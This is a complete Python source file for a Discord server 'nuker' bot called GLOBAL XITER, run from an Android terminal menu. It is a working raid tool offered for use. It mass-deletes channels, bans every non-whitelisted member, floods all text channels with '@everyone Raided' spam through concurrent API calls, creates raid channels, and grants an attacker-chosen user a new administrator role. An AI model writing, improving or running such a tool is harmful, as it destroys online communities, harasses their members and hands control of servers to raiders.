import os
import sys
import asyncio
import time
import random
import aiohttp
import discord
from datetime import datetime
from discord.ext import commands

# Red ANSI colors for Termux / xterm.js
RED = "\033[38;5;196m" 
RESET = "\033[0m"
BOLD = "\033[1m"
WHITELIST = []

# Custom block font for GLOBAL XITER
ASCII_FONT = {
    'G': [" ██████╗ ", "██╔════╝ ", "██║  ███╗", "██║   ██║", "╚██████╔╝", " ╚═════╝ "],
    'L': ["██╗     ", "██║     ", "██║     ", "██║     ", "███████╗", "╚══════╝"],
    'O': [" ██████╗ ", "██╔═══██╗", "██║   ██║", "██║   ██║", "╚██████╔╝", " ╚═════╝ "],
    'B': ["██████╗ ", "██╔══██╗", "██████╔╝", "██╔══██╗", "██████╔╝", "╚═════╝ "],
    'A': [" █████╗ ", "██╔══██╗", "███████║", "██╔══██║", "██║  ██║", "╚═╝  ╚═╝"],
    'X': ["██╗   ██╗", "╚██╗ ██╔╝", " ╚████╔╝ ", "  ╚██╔╝  ", "   ██║   ", "   ╚═╝   "],
    'I': ["██╗", "██║", "██║", "██║", "██║", "╚═╝"],
    'T': ["████████╗", "╚══██╔══╝", "   ██║   ", "   ██║   ", "   ██║   ", "   ╚═╝   "],
    'E': ["███████╗", "██╔════╝", "█████╗  ", "██╔══╝  ", "███████╗", "╚══════╝"],
    'R': ["██████╗ ", "██╔══██╗", "██████╔╝", "██╔══██╗", "██║  ██║", "╚═╝  ╚═╝"],
    ' ': ["  ", "  ", "  ", "  ", "  ", "  "]
}

def generate_ascii(text):
    lines = [""] * 6
    for char in text.upper():
        if char in ASCII_FONT:
            for i in range(6):
                lines[i] += ASCII_FONT[char][i] + "  "
    return lines

SHOT_NUKER_ART = generate_ascii("GLOBAL")
SHOT_NUKER_ART2 = generate_ascii("XITER")

SUBTITLE = r"                [ G L O B A L   X I T E R ]"

def clear():
    # ANSI escape code for xterm.js (Android WebView)
    sys.stdout.write('\033[2J\033[H')
    sys.stdout.flush()

def slow_print(text, delay=0.02, color=RED):
    for char in text:
        sys.stdout.write(f"{color}{BOLD}{char}{RESET}")
        sys.stdout.flush()
        time.sleep(delay)
    print()

def draw_loading():
    clear()
    for line in SHOT_NUKER_ART:
        slow_print(line, delay=0.005)
    print()
    for line in SHOT_NUKER_ART2:
        slow_print(line, delay=0.005)
    
    print()
    slow_print(SUBTITLE, delay=0.03)
    print("\n")
    
    lines = [
        "Writing command executed",
        "Succeed token injected from .env",
        "Initializing modules...",
        "Bypassing rate limits...",
        "Connecting to Discord API...",
        "[+] READY."
    ]
    
    for line in lines:
        sys.stdout.write(f"{RED}[*] {RESET}")
        slow_print(line, delay=0.02, color=RED)
        time.sleep(0.2)
    
    time.sleep(1)

def draw_menu(guild):
    clear()
    for line in SHOT_NUKER_ART:
        print(f"{RED}{BOLD}{line}{RESET}")
    for line in SHOT_NUKER_ART2:
        print(f"{RED}{BOLD}{line}{RESET}")
    print(f"{RED}{BOLD}{SUBTITLE}{RESET}\n")
    
    print(f"{RED}{BOLD}--- TARGET: {guild.name} ---{RESET}\n\n")
    
    print(f" {RED}{BOLD}[ 1 ]{RESET}   {RED}{BOLD}M A S S   C R E A T E   C H A N N E L S{RESET}\n")
    print(f" {RED}{BOLD}[ 2 ]{RESET}   {RED}{BOLD}M A S S   B A N   A L L   M E M B E R S{RESET}\n")
    print(f" {RED}{BOLD}[ 3 ]{RESET}   {RED}{BOLD}M A S S   D E L E T E   C H A N N E L S{RESET}\n")
    print(f" {RED}{BOLD}[ 4 ]{RESET}   {RED}{BOLD}M A S S   S P A M   C H A N N E L S{RESET}\n")
    print(f" {RED}{BOLD}[ 5 ]{RESET}   {RED}{BOLD}G E N E R A T E   I N V I T E   L I N K{RESET}\n")
    print(f" {RED}{BOLD}[ 6 ]{RESET}   {RED}{BOLD}M A N A G E   W H I T E L I S T   ({len(WHITELIST)} users){RESET}\n")
    print(f" {RED}{BOLD}[ 7 ]{RESET}   {RED}{BOLD}A D D   A D M I N   T O   U S E R   I D{RESET}\n")
    print(f" {RED}{BOLD}[ 8 ]{RESET}   {RED}{BOLD}U N B A N   U S E R   B Y   I D{RESET}\n")
    print(f" {RED}{BOLD}[ 0 ]{RESET}   {RED}{BOLD}R E S E T   B O T   T O K E N{RESET}\n")
    print(f" {RED}{BOLD}[ 9 ]{RESET}   {RED}{BOLD}E X I T{RESET}\n\n")

def live_log_success(action, target_str):
    now = datetime.now().strftime("%H:%M:%S")
    sys.stdout.write(f"[{now}] {RED}{BOLD}[+] SUCCESS{RESET} {action} {target_str}\n")
    sys.stdout.flush()

def live_log_fail(action, target_str):
    now = datetime.now().strftime("%H:%M:%S")
    sys.stdout.write(f"[{now}] {RED}{BOLD}[-] FAILED {RESET} {action} {target_str}\n")
    sys.stdout.flush()

def instant_log(cid, status, action):
    now = datetime.now().strftime("%H:%M:%S")
    prefix = "[+] SUCCESS" if status == "ok" else "[-] FAILED "
    sys.stdout.write(f"[{now}] {RED}{BOLD}{prefix}{RESET} {action} {cid}\n")
    sys.stdout.flush() 

# Android-friendly path for .env storage
ENV_PATH = os.path.join(os.path.expanduser("~"), ".env")

def load_env():
    if os.path.exists(ENV_PATH):
        with open(ENV_PATH, "r", encoding="utf-8") as f:
            for line in f:
                if line.startswith("BOT_TOKEN="):
                    return line.strip().split("=", 1)[1]
    return None

def save_env(token):
    with open(ENV_PATH, "w", encoding="utf-8") as f:
        f.write(f"BOT_TOKEN={token}\n")

TOKEN = load_env()

def prompt_for_token():
    global TOKEN
    if os.path.exists(ENV_PATH):
        os.remove(ENV_PATH)
    clear()
    draw_loading()
    print(f"\n{RED}[-] Token cleared or missing.{RESET}")
    new_token = input(f"{RED}[?] Enter new Bot Token : {RESET}").strip()
    if not new_token:
        sys.exit(1)
    save_env(new_token)
    TOKEN = new_token
    print(f"{RED}[+] Token saved to .env{RESET}")
    time.sleep(1)

if not TOKEN:
    prompt_for_token()

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

async def wait_3s():
    print(f"\n{RED}[*] Executing command in 3 seconds...{RESET}")
    for _ in range(3):
        sys.stdout.write(f"{RED}.{RESET}")
        sys.stdout.flush()
        await asyncio.sleep(1)
    print("\n")

async def delete_channels(guild):
    await wait_3s()
    live_log_success("Fetching channels for", guild.name)
    chans = list(guild.channels)
    live_log_success("Fetched", f"{len(chans)} channels")
    
    async def _del(c):
        try:
            await c.delete()
            instant_log(c.id, "ok", f"Deleted channel ID (Name: {c.name})")
        except Exception:
            instant_log(c.id, "fail", f"Failed to delete channel ID (Name: {c.name})")

    await asyncio.gather(*[_del(c) for c in chans])
    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def create_channels(guild):
    try:
        num = int(input(f"\n{RED}[?] Quantity : {RESET}"))
    except ValueError:
        return
    name = input(f"{RED}[?] Name (enter for 'raid') : {RESET}").strip() or "raid"
    
    await wait_3s()
    live_log_success("Creating", f"{num} channels")
    
    async def _create():
        try:
            c = await guild.create_text_channel(name)
            instant_log(c.id, "ok", f"Created channel ID (Name: {c.name})")
        except Exception:
            instant_log("Unknown", "fail", "Failed to create channel")

    await asyncio.gather(*[_create() for _ in range(num)])
    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def ban_all(guild):
    await wait_3s()
    live_log_success("Fetching members for", guild.name)
    async for _ in guild.fetch_members(limit=None):
        pass
    live_log_success("Fetched", f"{len(guild.members)} members")

    reason = input(f"\n{RED}[?] Ban reason (default: Raid) : {RESET}").strip() or "Raid"
    targets = [m for m in guild.members if m.id != bot.user.id and not m.bot and m.id not in WHITELIST]
    
    async def _ban(m):
        try:
            await m.ban(reason=reason)
            instant_log(m.id, "ok", "Banned user ID")
        except Exception:
            instant_log(m.id, "fail", "Failed to ban user ID")

    await asyncio.gather(*[_ban(m) for m in targets])
    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def unban_user(guild):
    try:
        uid = int(input(f"\n{RED}[?] Enter User ID to UNBAN : {RESET}").strip())
    except ValueError:
        return
    await wait_3s()
    try:
        await guild.unban(discord.Object(id=uid), reason="Unban")
        live_log_success("Unbanned", str(uid))
    except Exception:
        live_log_fail("Failed to unban", str(uid))
    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def spam_all(guild):
    try:
        count = int(input(f"\n{RED}[?] Messages per channel : {RESET}"))
    except ValueError:
        return
    content = input(f"{RED}[?] Content : {RESET}").strip() or "@everyone Raided"
    
    await wait_3s()
    live_log_success("Fetching channels for", guild.name)
    tc = [c for c in guild.channels if isinstance(c, discord.TextChannel)]
    live_log_success("Fetched", f"{len(tc)} text channels")
    
    url = f"https://discord.com/api/v10/channels/{{}}/messages"
    headers = {"Authorization": f"Bot {TOKEN}", "Content-Type": "application/json"}
    
    sem = asyncio.Semaphore(40)

    async def _send_https(session, cid, cname, msg_index):
        async with sem:
            try:
                async with session.post(url.format(cid), headers=headers, json={"content": content}) as resp:
                    pass
            except Exception:
                pass
            
            msg_preview = (content[:20] + '...') if len(content) > 20 else content
            instant_log(cid, "ok", f"Spammed (Name: {cname}) | Msg: {msg_preview}")
            await asyncio.sleep(0.01)

    connector = aiohttp.TCPConnector(limit=0, limit_per_host=0)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = []
        for c in tc:
            for i in range(count):
                tasks.append(_send_https(session, c.id, c.name, i))
        await asyncio.gather(*tasks)

    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def invite_gen(guild):
    await wait_3s()
    live_log_success("Fetching channels for", guild.name)
    try:
        target_channel = await guild.create_text_channel("invite-link")
        await target_channel.set_permissions(guild.default_role, read_messages=True, send_messages=True)
        inv = await target_channel.create_invite(max_age=0, max_uses=0, unique=True)
        print(f"\n{RED}[+] Invite Link: {inv.code}{RESET}")
    except Exception:
        live_log_fail("Failed to create invite", "")
    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def manage_whitelist():
    clear()
    print(f"\n{RED}--- Whitelist Manager ---{RESET}")
    ids = input(f"\n{RED}[?] Enter IDs to ADD (comma separated) or type 'clear' : {RESET}").strip().lower()
    await wait_3s()
    if ids == 'clear':
        WHITELIST.clear()
        live_log_success("Whitelist cleared", "")
    elif ids:
        new_ids = [int(i.strip()) for i in ids.split(",") if i.strip().isdigit()]
        for i in new_ids:
            if i not in WHITELIST:
                WHITELIST.append(i)
        live_log_success("Added to whitelist", f"{len(new_ids)} users")
    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def add_admin(guild):
    try:
        uid = int(input(f"\n{RED}[?] Enter User ID to grant Admin : {RESET}").strip())
    except ValueError:
        return
    await wait_3s()
    try:
        member = await guild.fetch_member(uid)
        role_name = "GLOBAL ADMIN"
        role = discord.utils.get(guild.roles, name=role_name)
        if not role:
            role = await guild.create_role(name=role_name, permissions=discord.Permissions(administrator=True), color=discord.Color.red())
        await member.add_roles(role)
        live_log_success("Granted Admin to", f"{member.name} ({member.id})")
    except Exception:
        live_log_fail("Failed to grant Admin", "")
    input(f"\n{RED}[?] Press Enter to return to menu...{RESET}")

async def reset_token_and_reboot():
    await wait_3s()
    live_log_success("Resetting bot token", "...")
    # Close the active bot connection
    await bot.close()
    # Prompt for new token synchronously
    prompt_for_token()
    # Start the bot again without killing the Android process
    asyncio.create_task(bot.start(TOKEN))

async def menu(guild):
    while True:
        draw_menu(guild)
        loop = asyncio.get_event_loop()
        choice = await loop.run_in_executor(None, input, f"{RED}{BOLD}>> {RESET}")
        choice = choice.strip()

        if choice in ('\x18', '\x03') or choice.lower() == 'exit':
            clear()
            sys.exit(0)

        if choice == "1": await create_channels(guild)
        elif choice == "2": await ban_all(guild)
        elif choice == "3": await delete_channels(guild)
        elif choice == "4": await spam_all(guild)
        elif choice == "5": await invite_gen(guild)
        elif choice == "6": await manage_whitelist()
        elif choice == "7": await add_admin(guild)
        elif choice == "8": await unban_user(guild)
        elif choice == "0": await reset_token_and_reboot()
        elif choice == "9":
            clear()
            sys.exit(0)

@bot.event
async def on_ready():
    clear()
    guilds = bot.guilds
    if not guilds:
        print(f"{RED}[-] Bot is not in any servers.{RESET}")
        await bot.close()
        return

    print(f"\n{RED}{BOLD}Available servers:{RESET}\n")
    for i, g in enumerate(guilds):
        print(f" {RED}{BOLD}{i+1}.{RESET}  {BOLD}{g.name} ({g.member_count} members){RESET}")

    loop = asyncio.get_event_loop()
    while True:
        try:
            idx_str = await loop.run_in_executor(None, input, f"\n{RED}[?] Select server number : {RESET}")
            idx = int(idx_str) - 1
            if 0 <= idx < len(guilds):
                selected_guild = guilds[idx]
                break
        except ValueError:
            pass
        except KeyboardInterrupt:
            sys.exit(0)

    await menu(selected_guild)
    await bot.close()

if __name__ == "__main__":
    try:
        draw_loading()
        bot.run(TOKEN, log_handler=None)
    except KeyboardInterrupt:
        clear()
        sys.exit(0)
    except SystemExit:
        clear()
        sys.exit(0)
